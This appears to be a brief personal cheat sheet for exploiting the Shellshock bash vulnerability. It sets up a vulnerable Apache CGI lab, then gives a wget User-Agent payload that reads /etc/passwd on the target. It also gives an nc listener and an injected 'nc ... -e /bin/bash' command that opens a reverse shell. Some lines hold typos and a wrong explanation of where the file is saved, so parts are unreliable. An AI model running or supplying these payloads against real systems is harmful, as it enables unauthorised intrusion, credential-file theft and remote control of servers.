Shellshock
> * $ **var_funtion='() { echo '_shellshock=example_';)'**
> > * Creates a function that will be used to set up shellshock on the target system.
> * $ **export var_function**
> * $ **bash**
> > * passes the function to a bash child shell.

> * ScripAlias /cgi-bin/ /usr/lib/cgi-bin/
> * <Directory "/usr/lib/cgi-bin">
> * Options +ExecCGI
> * AddHandler cgi-script .cgi
> * Options FollowSymLinks
> * </Directory>
> > * Add these lines to the end of the /etc/apache2/apache2.conf file.

> * #!/bin/bash
> * echo "Content-type: text/plain"
> * echo 
> * echo "The Time is:"
> * date
> > * create a _filename_.cgi file in the /usr/lib/cgi-bin/ directory with these lines in it.
> * chmod 755 _filename_.cgi
> > * changes permissions on _filename_.cgi
> * /etc/init.d/apache2/restart
> > * restarts apache2. The shellshock exploit can now be done from a remote server.

> * wget -U "() { test;};echo \"Content-type: text/plain\"; echo; echo; /bin/cat /etc/passwd" http://your-ip/cgi-bin/_filename_.cgi
> > * copies target server's /etc/passwd file and downloads it to a file on the remote server called _filename_.cgi
> * nc -lnvp 4444
> > * Starts listening on port 4444 in preparation to open a new shell. Shellshocking "nc _remote_server_ip_ 4444 -e /bin/bash" to the target will open a shell in the terminal that was listening.